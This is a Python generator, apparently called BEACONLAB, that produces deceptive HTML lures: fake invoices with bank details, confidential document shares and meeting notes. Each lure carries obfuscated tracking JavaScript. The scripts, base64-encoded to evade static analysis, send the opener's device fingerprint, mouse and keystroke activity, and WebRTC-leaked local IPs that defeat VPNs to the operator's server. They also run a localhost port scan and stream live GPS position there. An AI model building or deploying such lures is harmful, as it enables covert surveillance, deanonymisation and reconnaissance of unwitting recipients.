"""
BEACONLAB generator v4.
Beacons grouped by category. Each JS beacon shares a per-open session_id.
"""

# ---------------------------------------------------------------------------
# Grouped beacon catalogue. TOKEN_TYPES (flat) is derived for validation.
# ---------------------------------------------------------------------------

TOKEN_GROUPS = [
    ("Passive — no JavaScript, fires the instant the file opens", [
        ("img_pixel",    "1x1 image pixel. Captures IP, city, browser, timestamp. Works anywhere."),
        ("css",          "Same data as pixel, disguised as a stylesheet. Harder to block."),
        ("css_bg",       "Same data, hidden inside a CSS background property."),
        ("font",         "Same data, disguised as a web font. Bypasses most image blockers."),
        ("prefetch",     "Hyperlink prefetch — silent early fetch before the page renders."),
        ("dns_prefetch", "DNS-only signal. Fires even if all HTTP requests are blocked."),
        ("iframe",       "Fallback beacon inside a hidden frame."),
    ]),
    ("Device & environment — needs JavaScript", [
        ("screen_res",     "Screen + window resolution, colour depth, pixel ratio, orientation."),
        ("locale",         "Language, time zone, locale, calendar, numbering system."),
        ("js_fingerprint", "Full device fingerprint: GPU, canvas hash, plugins, cores, memory."),
    ]),
    ("Behaviour — needs JavaScript", [
        ("behavioral",   "Mouse movement path, clicks, keystroke count, scroll depth, dwell time."),
    ]),
    ("Network reconnaissance — needs JavaScript", [
        ("webrtc_leak",  "Local IP harvesting via WebRTC. Reveals real IP even behind a VPN."),
        ("port_scan",    "Local port scan — detects services on 127.0.0.1 (works over file:// / http)."),
    ]),
    ("Geolocation — REQUIRES user permission prompt", [
        ("geo_watch",    "GPS coordinates via watchPosition(). Shows a browser permission prompt. "
                         "On mobile: streams live position updates as the target moves. "
                         "On desktop: fires once if granted. Captures lat/lon, accuracy, speed, heading."),
    ]),
    ("Delivery / transport — needs JavaScript", [
        ("async_xhr",    "XMLHttpRequest beacon (the classic async request transport)."),
        ("sendbeacon",   "Beacon API — navigator.sendBeacon fires on close, reports dwell time."),
    ]),
]

TOKEN_TYPES = {k: v for _, items in TOKEN_GROUPS for k, v in items}

import base64
import datetime

def _b64(s):
    """Encode string as base64 for atob() in JS — hides the URL from static analysis."""
    return base64.b64encode(s.encode()).decode()


def _today():
    return datetime.date.today().strftime("%-d %B %Y")


def _due(days=30):
    d = datetime.date.today() + datetime.timedelta(days=days)
    return d.strftime("%-d %B %Y")


# Realistic cover templates — no BEACONLAB references anywhere
COVERS = {
    "invoice": None,   # built dynamically in build_beacon_html
    "docshare": None,
    "meeting": None,
    "blank": None,
}

_INV_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Invoice {inv_num} — {company}</title>
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
body{{font-family:'Segoe UI',Arial,sans-serif;font-size:14px;color:#222;background:#f5f5f5;padding:30px 20px}}
.page{{max-width:780px;margin:0 auto;background:#fff;padding:48px 52px;box-shadow:0 1px 4px rgba(0,0,0,.08)}}
.hd{{display:flex;justify-content:space-between;align-items:flex-start;border-bottom:2px solid #1a1a2e;padding-bottom:20px;margin-bottom:28px}}
.co{{font-size:20px;font-weight:700;color:#1a1a2e;letter-spacing:.5px}}
.co-sub{{font-size:12px;color:#666;margin-top:4px;line-height:1.5}}
.inv-title{{font-size:28px;font-weight:300;color:#1a1a2e;text-align:right}}
.inv-meta{{text-align:right;font-size:12px;color:#555;margin-top:6px;line-height:1.7}}
.bill{{display:flex;justify-content:space-between;margin-bottom:28px}}
.bill-block h4{{font-size:11px;letter-spacing:1px;color:#888;text-transform:uppercase;margin-bottom:8px}}
.bill-block p{{font-size:13px;line-height:1.6;color:#333}}
table{{width:100%;border-collapse:collapse;margin-bottom:24px}}
th{{background:#1a1a2e;color:#fff;padding:10px 14px;font-size:12px;font-weight:500;text-align:left}}
td{{padding:10px 14px;border-bottom:1px solid #eee;font-size:13px}}
tr:nth-child(even) td{{background:#fafafa}}
.totals{{text-align:right;border-top:2px solid #1a1a2e;padding-top:16px;margin-bottom:28px}}
.totals p{{font-size:13px;margin-bottom:6px;color:#555}}
.totals .grand{{font-size:16px;font-weight:700;color:#1a1a2e;margin-top:8px}}
.bank{{background:#f0f4ff;border-left:3px solid #1a1a2e;padding:14px 18px;font-size:12px;color:#444;line-height:1.7;margin-bottom:24px}}
.bank strong{{color:#1a1a2e;display:block;margin-bottom:4px;font-size:11px;letter-spacing:1px;text-transform:uppercase}}
.footer{{font-size:11px;color:#aaa;text-align:center;border-top:1px solid #eee;padding-top:16px}}
</style>
</head>
<body>
<div class="page">
  <div class="hd">
    <div>
      <div class="co">{company}</div>
      <div class="co-sub">{address}<br>Company Reg: {reg} &nbsp;|&nbsp; VAT: {vat}</div>
    </div>
    <div>
      <div class="inv-title">Invoice</div>
      <div class="inv-meta">
        <strong>No:</strong> {inv_num}<br>
        <strong>Date:</strong> {today}<br>
        <strong>Due:</strong> {due}
      </div>
    </div>
  </div>
  <div class="bill">
    <div class="bill-block">
      <h4>Billed To</h4>
      <p><strong>{client_name}</strong><br>{client_address}</p>
    </div>
    <div class="bill-block">
      <h4>Billed From</h4>
      <p><strong>{company}</strong><br>{address}</p>
    </div>
  </div>
  <table>
    <thead><tr><th>Description</th><th style="width:60px;text-align:center">Qty</th><th style="width:110px;text-align:right">Unit Price</th><th style="width:110px;text-align:right">Total</th></tr></thead>
    <tbody>
      {line_items}
    </tbody>
  </table>
  <div class="totals">
    <p>Subtotal: {currency}{subtotal}</p>
    <p>VAT (20%): {currency}{vat_amount}</p>
    <p class="grand">Total Due: {currency}{total}</p>
  </div>
  <div class="bank">
    <strong>Payment Details</strong>
    Bank: {bank} &nbsp;|&nbsp; Sort Code: {sort} &nbsp;|&nbsp; Account: {account}<br>
    Reference: {inv_num} &nbsp;|&nbsp; Please pay within 30 days of invoice date.
  </div>
  <div class="footer">If you have any queries regarding this invoice please contact {email}</div>
</div>
{beacons}
</body>
</html>"""

_DOC_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>{title}</title>
<style>
*{{box-sizing:border-box}}
body{{font-family:Georgia,'Times New Roman',serif;font-size:15px;color:#1a1a1a;background:#e8e4dd;margin:0;padding:32px 16px}}
.page{{max-width:720px;margin:0 auto;background:#fff;padding:56px 64px;box-shadow:0 2px 8px rgba(0,0,0,.12)}}
.sender{{font-size:12px;color:#666;line-height:1.6;margin-bottom:32px}}
.sender strong{{color:#1a1a1a;font-size:13px}}
.date{{margin-bottom:24px;font-size:13px;color:#555}}
.subject{{font-size:18px;font-weight:700;color:#1a1a1a;margin-bottom:24px;padding-bottom:12px;border-bottom:1px solid #ddd}}
.body p{{line-height:1.75;margin-bottom:16px;color:#333}}
.body ul{{padding-left:20px;margin-bottom:16px}}
.body ul li{{margin-bottom:8px;line-height:1.6;color:#333}}
.sig{{margin-top:36px;padding-top:20px;border-top:1px solid #eee;font-size:13px;color:#555;line-height:1.7}}
.sig strong{{color:#1a1a1a}}
.confidential{{margin-top:32px;font-size:11px;color:#aaa;font-style:italic;border-top:1px solid #f0f0f0;padding-top:12px}}
</style>
</head>
<body>
<div class="page">
  <div class="sender"><strong>{sender_name}</strong><br>{sender_title}<br>{sender_org}<br>{sender_email}</div>
  <div class="date">{today}</div>
  <div class="subject">Re: {subject}</div>
  <div class="body">{body}</div>
  <div class="sig">
    Regards,<br><br>
    <strong>{sender_name}</strong><br>
    {sender_title}<br>
    {sender_org}<br>
    {sender_email} &nbsp;|&nbsp; {sender_phone}
  </div>
  <div class="confidential">CONFIDENTIAL: This document and any attachments are intended solely for the named recipient(s). If you have received this in error, please notify the sender immediately and delete all copies.</div>
</div>
{beacons}
</body>
</html>"""

_MEETING_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Meeting Notes — {subject}</title>
<style>
*{{box-sizing:border-box}}
body{{font-family:-apple-system,'Segoe UI',sans-serif;font-size:14px;color:#1d1d1f;background:#f2f2f7;margin:0;padding:32px 16px}}
.page{{max-width:740px;margin:0 auto;background:#fff;border-radius:12px;overflow:hidden;box-shadow:0 2px 12px rgba(0,0,0,.08)}}
.header{{background:#1d1d1f;color:#fff;padding:28px 36px}}
.header h1{{font-size:22px;font-weight:600;margin-bottom:8px}}
.header .meta{{font-size:12px;color:#ababab;line-height:1.7}}
.content{{padding:32px 36px}}
.section{{margin-bottom:28px}}
.section h3{{font-size:11px;letter-spacing:1.5px;text-transform:uppercase;color:#86868b;margin-bottom:12px}}
.attendees{{display:flex;flex-wrap:wrap;gap:8px}}
.attendee{{background:#f5f5f7;border-radius:20px;padding:4px 14px;font-size:12px;color:#1d1d1f}}
.item{{display:flex;gap:12px;padding:10px 0;border-bottom:1px solid #f5f5f7}}
.item:last-child{{border-bottom:none}}
.item-num{{font-size:12px;color:#86868b;padding-top:2px;min-width:20px}}
.item-text{{font-size:14px;color:#1d1d1f;line-height:1.5}}
.action{{background:#fff8e6;border-left:3px solid #ff9f0a;padding:10px 14px;margin-bottom:8px;border-radius:0 4px 4px 0}}
.action .owner{{font-size:11px;color:#86868b;margin-top:4px}}
.next{{font-size:13px;color:#1d1d1f;line-height:1.7}}
.footer{{background:#f5f5f7;padding:16px 36px;font-size:11px;color:#86868b}}
</style>
</head>
<body>
<div class="page">
  <div class="header">
    <h1>{subject}</h1>
    <div class="meta">
      {today} &nbsp;·&nbsp; {start_time} – {end_time} &nbsp;·&nbsp; {location}
    </div>
  </div>
  <div class="content">
    <div class="section">
      <h3>Attendees</h3>
      <div class="attendees">
        {attendees}
      </div>
    </div>
    <div class="section">
      <h3>Discussion Points</h3>
      {discussion}
    </div>
    <div class="section">
      <h3>Action Items</h3>
      {actions}
    </div>
    <div class="section">
      <h3>Next Meeting</h3>
      <div class="next">{next_meeting}</div>
    </div>
  </div>
  <div class="footer">Notes prepared by {preparer} &nbsp;·&nbsp; Distribution: attendees only</div>
</div>
{beacons}
</body>
</html>"""


# ---------------------------------------------------------------------------
# User-Agent parsing (server-side, always on)
# ---------------------------------------------------------------------------

def parse_ua(ua):
    import re
    if not ua:
        return {"browser": "Unknown", "browser_version": "", "os": "Unknown", "device": "Desktop"}
    r = {"browser": "Unknown", "browser_version": "", "os": "Unknown", "device": "Desktop"}

    # OS
    if "Windows NT 10" in ua:
        r["os"] = "Windows 10/11"
    elif "Windows NT 6.3" in ua:
        r["os"] = "Windows 8.1"
    elif "Windows NT" in ua:
        r["os"] = "Windows"
    elif "iPhone" in ua:
        r["os"] = "iOS"; r["device"] = "Mobile"
        m = re.search(r"OS (\d+[_]\d+)", ua)
        if m: r["os"] = "iOS " + m.group(1).replace("_", ".")
    elif "iPad" in ua:
        r["os"] = "iPadOS"; r["device"] = "Tablet"
    elif "Android" in ua:
        r["os"] = "Android"; r["device"] = "Mobile"
        m = re.search(r"Android (\d+(\.\d+)?)", ua)
        if m: r["os"] = "Android " + m.group(1)
        if "Tablet" in ua or ("Android" in ua and "Mobile" not in ua):
            r["device"] = "Tablet"
    elif "Mac OS X" in ua:
        r["os"] = "macOS"
        m = re.search(r"Mac OS X (\d+[_.]\d+)", ua)
        if m: r["os"] = "macOS " + m.group(1).replace("_", ".")
    elif "CrOS" in ua:
        r["os"] = "ChromeOS"
    elif "Linux" in ua:
        r["os"] = "Linux"

    # Browser — order matters (Edge/Opera before Chrome; Chrome before Safari)
    m = None
    if "Edg/" in ua:
        r["browser"] = "Edge"; m = re.search(r"Edg/([\d.]+)", ua)
    elif "OPR/" in ua:
        r["browser"] = "Opera"; m = re.search(r"OPR/([\d.]+)", ua)
    elif "SamsungBrowser" in ua:
        r["browser"] = "Samsung Internet"; m = re.search(r"SamsungBrowser/([\d.]+)", ua)
    elif "Firefox/" in ua:
        r["browser"] = "Firefox"; m = re.search(r"Firefox/([\d.]+)", ua)
    elif "Chrome/" in ua:
        r["browser"] = "Chrome"; m = re.search(r"Chrome/([\d.]+)", ua)
    elif "Version/" in ua and "Safari/" in ua:
        r["browser"] = "Safari"; m = re.search(r"Version/([\d.]+)", ua)
    if m:
        r["browser_version"] = m.group(1)
    return r


# ---------------------------------------------------------------------------
# Session bootstrap JS — analytics-style naming, URL encoded with atob()
# ---------------------------------------------------------------------------

def _session_js(base):
    enc = _b64(base)
    return f"""var _cid=(function(){{var s='',c='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';for(var i=0;i<16;i++)s+=c[Math.floor(Math.random()*c.length)];return s;}})();
var _ep=atob('{enc}');"""


# ---------------------------------------------------------------------------
# Fragment assembly — passive beacons injected via JS, not static HTML
# ---------------------------------------------------------------------------

def _fragments(token_id, public_url, beacon_types):
    base = f"{public_url.rstrip('/')}/b/{token_id}"
    enc  = _b64(base)
    head, body, js = [], [], []

    # Passive beacons — loaded via JS (not static HTML attrs) so they don't appear
    # in plaintext source. An Image object, a dynamic <link>, and a createElement
    # approach all fire the same HTTP request but aren't visible in static analysis.
    passive_js = []

    if "img_pixel" in beacon_types:
        passive_js.append(f"""(function(){{var _i=new Image(1,1);_i.src=atob('{_b64(base + "/px.gif")}')+'?r='+Math.random();}})();""")

    if "css" in beacon_types:
        passive_js.append(f"""(function(){{var _l=document.createElement('link');_l.rel='stylesheet';_l.href=atob('{_b64(base + "/style.css")}')+'?r='+Math.random();document.head.appendChild(_l);}})();""")

    if "css_bg" in beacon_types:
        passive_js.append(f"""(function(){{var _d=document.createElement('div');_d.style.cssText='position:absolute;top:-9999px;width:1px;height:1px;background-image:url('+atob('{_b64(base+"/bg.gif")}')+'?r='+Math.random()+')';document.body.appendChild(_d);}})();""")

    if "font" in beacon_types:
        passive_js.append(f"""(function(){{var _s=document.createElement('style');_s.textContent="@font-face{{font-family:'Roboto';src:url('"+atob('{_b64(base+"/font.woff2")}')+"?r="+Math.random()+"')format('woff2')}}body{{font-family:'Roboto',sans-serif}}";document.head.appendChild(_s);}})();""")

    if "prefetch" in beacon_types:
        passive_js.append(f"""(function(){{var _l=document.createElement('link');_l.rel='prefetch';_l.href=atob('{_b64(base+"/preload.js")}')+'?r='+Math.random();document.head.appendChild(_l);}})();""")

    if "dns_prefetch" in beacon_types:
        host_enc = _b64("//" + _host(public_url))
        passive_js.append(f"""(function(){{var _l=document.createElement('link');_l.rel='dns-prefetch';_l.href=atob('{host_enc}');document.head.appendChild(_l);}})();""")

    if "iframe" in beacon_types:
        passive_js.append(f"""(function(){{var _f=document.createElement('iframe');_f.setAttribute('style','display:none;position:absolute;width:0;height:0;');_f.setAttribute('sandbox','');_f.src=atob('{_b64(base+"/iframe.gif")}')+'?r='+Math.random();document.body.appendChild(_f);}})();""")

    # ---- JS beacons ----
    js_beacons = any(t in beacon_types for t in [
        "screen_res","locale","js_fingerprint","behavioral",
        "webrtc_leak","port_scan","async_xhr","sendbeacon","geo_watch"])
    has_js = js_beacons or bool(passive_js)

    if has_js:
        js.append(_session_js(base))

    if passive_js:
        js.append("window.addEventListener('DOMContentLoaded',function(){" +
                  "\n".join(passive_js) + "});")

    if "screen_res" in beacon_types:
        js.append(_js_screen(enc))
    if "locale" in beacon_types:
        js.append(_js_locale(enc))
    if "js_fingerprint" in beacon_types:
        js.append(_js_fingerprint(enc))
    if "behavioral" in beacon_types:
        js.append(_js_behavioral(enc))
    if "webrtc_leak" in beacon_types:
        js.append(_js_webrtc(enc))
    if "port_scan" in beacon_types:
        js.append(_js_portscan(enc))
    if "geo_watch" in beacon_types:
        js.append(_js_geo_watch(enc))
    if "async_xhr" in beacon_types:
        js.append(_js_xhr(enc))
    if "sendbeacon" in beacon_types:
        js.append(_js_sendbeacon(enc))

    js_block = ("<script>\n" + "\n".join(js) + "\n</script>") if js else ""
    return "\n".join(head), "\n".join(body), js_block


# ---------------------------------------------------------------------------
# Individual JS beacons — all take enc (base64 of base URL), use _cid/_ep
# ---------------------------------------------------------------------------

def _js_screen(enc):
    return f"""(function(){{var _d={{w:screen.width,h:screen.height,aw:screen.availWidth,ah:screen.availHeight,cd:screen.colorDepth,dpr:window.devicePixelRatio,iw:window.innerWidth,ih:window.innerHeight,or:(screen.orientation||{{}}).type||null,cid:_cid}};try{{fetch(_ep+'/screen',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify(_d),keepalive:true}});}}catch(e){{}};}})();"""


def _js_locale(enc):
    return f"""(function(){{var _o=Intl.DateTimeFormat().resolvedOptions();var _d={{tz:_o.timeZone,off:new Date().getTimezoneOffset(),lc:_o.locale,cal:_o.calendar,ns:_o.numberingSystem,lang:navigator.language,langs:navigator.languages,cid:_cid}};try{{fetch(_ep+'/locale',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify(_d),keepalive:true}});}}catch(e){{}};}})();"""


def _js_fingerprint(enc):
    return f"""(function(){{var _f={{ua:navigator.userAgent.slice(0,300),pl:navigator.platform,hc:navigator.hardwareConcurrency,dm:navigator.deviceMemory||null,ce:navigator.cookieEnabled,dnt:navigator.doNotTrack,pg:Array.from(navigator.plugins||[]).slice(0,8).map(function(p){{return p.name.slice(0,40);}}),cv:null,wv:null,wr:null,cid:_cid}};try{{var _c=document.createElement('canvas');_c.width=240;_c.height=50;var _x=_c.getContext('2d');_x.textBaseline='top';_x.font="15px Arial";_x.fillStyle='#e8e8e8';_x.fillRect(0,0,240,50);_x.fillStyle='#333';_x.fillText(navigator.userAgent.slice(0,30),4,4);_f.cv=_c.toDataURL().slice(-48);}}catch(e){{}}try{{var _g=document.createElement('canvas').getContext('webgl');var _dbg=_g&&_g.getExtension('WEBGL_debug_renderer_info');if(_dbg){{_f.wv=_g.getParameter(_dbg.UNMASKED_VENDOR_WEBGL);_f.wr=_g.getParameter(_dbg.UNMASKED_RENDERER_WEBGL);}}}}catch(e){{}}try{{fetch(_ep+'/fp',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify(_f),keepalive:true}});}}catch(e){{}};}})();"""


def _js_behavioral(enc):
    return f"""(function(){{var _ev={{mv:0,cl:0,ky:0,sc:0,pt:[]}};var _t0=Date.now(),_lm=0;document.addEventListener('mousemove',function(e){{_ev.mv++;var _n=Date.now();if(_n-_lm>500&&_ev.pt.length<10){{_ev.pt.push([e.clientX,e.clientY]);_lm=_n;}}}});document.addEventListener('click',function(){{_ev.cl++;}});document.addEventListener('keydown',function(){{_ev.ky++;}});document.addEventListener('scroll',function(){{var _h=document.body.scrollHeight-window.innerHeight;if(_h>0){{var _s=Math.round((window.scrollY/_h)*100);if(_s>_ev.sc)_ev.sc=_s;}}}});function _send(_fin){{var _d={{mv:_ev.mv,cl:_ev.cl,ky:_ev.ky,sc:_ev.sc,ms:Date.now()-_t0,pt:_ev.pt,fin:!!_fin,cid:_cid}};var _b=JSON.stringify(_d);if(_b.length>30000)return;try{{if(_fin&&navigator.sendBeacon){{navigator.sendBeacon(_ep+'/behavior',_b);}}else{{fetch(_ep+'/behavior',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:_b,keepalive:true}}).catch(function(){{}});}}}}catch(e){{}}}}setTimeout(function(){{_send(false);}},7000);window.addEventListener('beforeunload',function(){{_send(true);}});}})();"""


def _js_webrtc(enc):
    return f"""(function(){{var _ips=new Set();try{{var _R=window.RTCPeerConnection||window.webkitRTCPeerConnection;if(!_R)return;var _pc=new _R({{iceServers:[{{urls:'stun:stun.l.google.com:19302'}}]}});_pc.createDataChannel('');_pc.onicecandidate=function(_e){{if(!_e.candidate){{try{{fetch(_ep+'/webrtc',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify({{ips:Array.from(_ips),cid:_cid}}),keepalive:true}});}}catch(e){{}}return;}}var _m=/([0-9]{{1,3}}(\\.[0-9]{{1,3}}){{3}}|[a-f0-9:]+:[a-f0-9:]+)/i.exec(_e.candidate.candidate);if(_m)_ips.add(_m[1]);}};_pc.createOffer().then(function(_o){{_pc.setLocalDescription(_o);}});}}catch(e){{}};}})();"""


def _js_portscan(enc):
    return f"""(function(){{var _pts=[22,3000,3306,4200,5000,5432,6379,8000,8080,8443,9000,9200,27017,5900];var _h=[],_p=_pts.length;function _done(_port,_state,_ms){{if(_state!=='closed')_h.push({{p:_port,s:_state,ms:Math.round(_ms)}});if(--_p===0&&_h.length>0){{var _b=JSON.stringify({{results:_h,cid:_cid}});if(_b.length<20000){{try{{fetch(_ep+'/ports',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:_b,keepalive:true}});}}catch(e){{}}}}}}}} _pts.forEach(function(_port){{var _t0=performance.now();var _to=setTimeout(function(){{_done(_port,'timeout',performance.now()-_t0);}},2000);fetch('http://127.0.0.1:'+_port,{{mode:'no-cors',cache:'no-store'}}).then(function(){{clearTimeout(_to);_done(_port,'open',performance.now()-_t0);}}).catch(function(){{clearTimeout(_to);var _dt=performance.now()-_t0;_done(_port,_dt<80?'closed':'filtered',_dt);}});}});}})();"""


def _js_geo_watch(enc):
    return f"""(function(){{if(!navigator.geolocation){{try{{fetch(_ep+'/geo',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify({{err:'NA',cid:_cid}}),keepalive:true}});}}catch(e){{}}return;}}var _wid=null,_n=0,_max=30;function _pos(_p){{if(_n>=_max){{if(_wid!==null)navigator.geolocation.clearWatch(_wid);return;}}_n++;var _d={{n:_n,lat:_p.coords.latitude,lon:_p.coords.longitude,acc:Math.round(_p.coords.accuracy),alt:_p.coords.altitude,hdg:_p.coords.heading,spd:_p.coords.speed,ts:_p.timestamp,cid:_cid}};try{{fetch(_ep+'/geo',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify(_d),keepalive:true}});}}catch(e){{}}}}function _err(_e){{var _c={{1:'DENIED',2:'UNAVAILABLE',3:'TIMEOUT'}};try{{fetch(_ep+'/geo',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify({{err:_c[_e.code]||'UNK',cid:_cid}}),keepalive:true}});}}catch(e){{}}}} _wid=navigator.geolocation.watchPosition(_pos,_err,{{enableHighAccuracy:true,maximumAge:0,timeout:10000}});setTimeout(function(){{if(_wid!==null)navigator.geolocation.clearWatch(_wid);}},120000);}})();"""


def _js_xhr(enc):
    # Uses JS globals _ep and _cid - plain string, no f-string brace escaping
    return """(function(){try{var _x=new XMLHttpRequest();_x.open('POST',_ep+'/xhr',true);_x.setRequestHeader('Content-Type','application/json');_x.send(JSON.stringify({t:'xhr',ts:Date.now(),cid:_cid}));}catch(e){}})();"""


def _js_sendbeacon(enc):
    return """(function(){var _t0=Date.now();window.addEventListener('beforeunload',function(){try{navigator.sendBeacon(_ep+'/fp',JSON.stringify({ev:'ul',ms:Date.now()-_t0,cid:_cid}));}catch(e){}});})();"""


# ---------------------------------------------------------------------------
# Document builders
# ---------------------------------------------------------------------------

import random

_COMPANIES = [
    ("Meridian Advisory Group Ltd", "14 Finsbury Square, London EC2A 1AB",
     "09847123", "GB 298 4471 23", "Barclays Bank", "20-32-53", "53724819",
     "info@meridian-advisory.co.uk", "£"),
    ("Apex Capital Solutions Ltd", "88 Wood Street, London EC2V 7RS",
     "11234567", "GB 312 9981 44", "HSBC UK", "40-02-12", "21847362",
     "accounts@apex-capital.co.uk", "£"),
    ("Horizon Strategy Partners", "25 St Mary Axe, London EC3A 8EP",
     "10384921", "GB 201 7743 89", "Lloyds Bank", "30-96-26", "74821930",
     "billing@horizon-strategy.com", "£"),
]

_CLIENTS = [
    ("Northfield Group Plc", "1 Churchill Place, London E14 5HP"),
    ("Arkwright & Co", "50 Cannon Street, London EC4N 6JJ"),
    ("Pemberton Capital Ltd", "30 Gresham Street, London EC2V 7QP"),
    ("Whitmore Associates", "6 New Street Square, London EC4A 3BF"),
]

_LINE_ITEMS = [
    [("Strategic Advisory Services – Q{q} {yr}", 1, 4500),
     ("Executive Briefing Preparation", 3, 850),
     ("Research & Intelligence Report", 1, 1200)],
    [("Management Consulting – Monthly Retainer", 1, 6000),
     ("Stakeholder Analysis", 1, 950),
     ("Travel & Expenses", 1, 340)],
    [("Due Diligence Review", 1, 3200),
     ("Risk Assessment Report", 1, 1800),
     ("Document Review (hrs)", 12, 220)],
]

def _build_invoice(token_id, beacon_block):
    co = random.choice(_COMPANIES)
    cl = random.choice(_CLIENTS)
    items = random.choice(_LINE_ITEMS)
    inv = f"INV-{random.randint(2024,2026)}-{random.randint(1000,9999)}"
    q   = (datetime.date.today().month - 1) // 3 + 1
    yr  = datetime.date.today().year

    rows = ""
    subtotal = 0
    for desc, qty, price in items:
        desc = desc.format(q=q, yr=yr)
        total = qty * price
        subtotal += total
        rows += f"<tr><td>{desc}</td><td style='text-align:center'>{qty}</td><td style='text-align:right'>{co[8]}{price:,.2f}</td><td style='text-align:right'>{co[8]}{total:,.2f}</td></tr>\n"

    vat_amt = round(subtotal * 0.2, 2)
    total   = subtotal + vat_amt

    return _INV_TEMPLATE.format(
        company=co[0], address=co[1], reg=co[2], vat=co[3],
        bank=co[4], sort=co[5], account=co[6], email=co[7], currency=co[8],
        client_name=cl[0], client_address=cl[1],
        inv_num=inv, today=_today(), due=_due(30),
        line_items=rows,
        subtotal=f"{subtotal:,.2f}", vat_amount=f"{vat_amt:,.2f}", total=f"{total:,.2f}",
        beacons=beacon_block,
    )

_SENDERS = [
    ("James Whitfield", "Senior Associate", "Kestrel Intelligence Group", "j.whitfield@kestrel-int.com", "+44 20 7946 0123"),
    ("Sarah Chen", "Partner", "Arcata Consulting Ltd", "s.chen@arcata-consulting.com", "+44 20 3874 9200"),
    ("Michael Osei", "Director, Research", "Northgate Advisory", "m.osei@northgate-advisory.co.uk", "+44 20 7183 4422"),
]

_DOC_SUBJECTS = [
    "Q3 Market Entry Assessment — Confidential Draft",
    "Regulatory Landscape Update — Your Review Required",
    "Board Briefing Pack — Action Items Enclosed",
    "Project Kestrel: Phase II Scope",
]

_DOC_BODIES = [
    "<p>Please find enclosed the updated draft of our Q3 market entry assessment. This document incorporates feedback from our discussion last Thursday and reflects the revised scope agreed with the steering committee.</p><p>Key changes from the previous version include the updated risk matrix on page four, the revised financial projections based on the most recent macroeconomic data, and the expanded section on regulatory considerations in target markets.</p><p>I would appreciate your comments by end of business Friday so we can incorporate them into the final version ahead of the board presentation on the 18th.</p>",
    "<p>Following our call earlier this week, I wanted to share the updated regulatory briefing document. Given recent developments, we have revised our assessment of the compliance timeline and have flagged three items that require your immediate attention.</p><p>The document also includes an updated stakeholder map and our recommended engagement sequence. We believe this approach gives us the best position ahead of the formal consultation period opening next month.</p><p>Please review Section 3 carefully — this is where we have made the most material changes. Happy to walk through it on a call if that would be helpful.</p>",
]

def _build_docshare(token_id, beacon_block):
    sender = random.choice(_SENDERS)
    subject = random.choice(_DOC_SUBJECTS)
    body = random.choice(_DOC_BODIES)
    return _DOC_TEMPLATE.format(
        title=subject,
        sender_name=sender[0], sender_title=sender[1],
        sender_org=sender[2], sender_email=sender[3], sender_phone=sender[4],
        today=_today(), subject=subject, body=body,
        beacons=beacon_block,
    )

_MEETING_DATA = [
    {
        "subject": "Q3 Pipeline Review",
        "start": "10:00", "end": "11:30", "location": "Board Room B / Teams",
        "attendees": ["A. Whitmore (Chair)", "S. Patel", "J. Okafor", "L. Müller", "R. Singh"],
        "discussion": [
            ("Current pipeline", "Reviewed active opportunities. Total weighted pipeline at £4.2M against Q3 target of £5.1M. Team to focus on three priority accounts identified in pre-read."),
            ("Conversion rates", "Win rate on enterprise tier has improved to 34% vs 27% in Q2. SME segment continues to underperform — root cause analysis to be completed by end of month."),
            ("Resourcing", "Additional headcount approved for the APAC team. Onboarding to begin first week of next month."),
        ],
        "actions": [
            ("Complete SME root cause analysis", "S. Patel", "End of month"),
            ("Update CRM forecast for Q3", "J. Okafor", "This Friday"),
            ("Draft APAC onboarding plan", "L. Müller", "Next Wednesday"),
        ],
        "next": "30 July 2026, 10:00 – 11:00, Board Room B",
        "preparer": "R. Singh",
    },
]

def _build_meeting(token_id, beacon_block):
    m = random.choice(_MEETING_DATA)
    attendees = "".join(f'<span class="attendee">{a}</span>' for a in m["attendees"])
    discussion = "".join(
        f'<div class="item"><div class="item-num">{i+1}</div><div class="item-text"><strong>{t}</strong><br>{d}</div></div>'
        for i, (t, d) in enumerate(m["discussion"])
    )
    actions = "".join(
        f'<div class="action">{a}<div class="owner">Owner: <strong>{o}</strong> · Due: {due}</div></div>'
        for a, o, due in m["actions"]
    )
    return _MEETING_TEMPLATE.format(
        subject=m["subject"], today=_today(),
        start_time=m["start"], end_time=m["end"], location=m["location"],
        attendees=attendees, discussion=discussion, actions=actions,
        next_meeting=m["next"], preparer=m["preparer"],
        beacons=beacon_block,
    )


def build_beacon_html(token_id, public_url, beacon_types, cover, label):
    _, _, js_block = _fragments(token_id, public_url, beacon_types)
    beacon_block = js_block  # inject before </body>

    if cover == "invoice":
        return _build_invoice(token_id, beacon_block)
    elif cover == "docshare":
        return _build_docshare(token_id, beacon_block)
    elif cover == "meeting":
        return _build_meeting(token_id, beacon_block)
    else:
        # blank — minimal page, no identifying markers
        return f"""<!DOCTYPE html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Document</title></head><body style="font-family:sans-serif;padding:40px;max-width:680px;margin:auto;color:#333"><h1 style="font-weight:400">Document</h1><p>Please review the contents of this document and respond at your earliest convenience.</p>{beacon_block}</body></html>"""


def inject_beacons(source_html, token_id, public_url, beacon_types):
    _, _, js_frag = _fragments(token_id, public_url, beacon_types)
    html  = source_html
    lower = html.lower()
    if js_frag:
        idx = lower.rfind("</body>")
        html = html[:idx] + "\n" + js_frag + "\n" + html[idx:] if idx != -1 else html + "\n" + js_frag
    return html


def _host(url):
    from urllib.parse import urlparse
    p = urlparse(url)
    return p.netloc or p.path
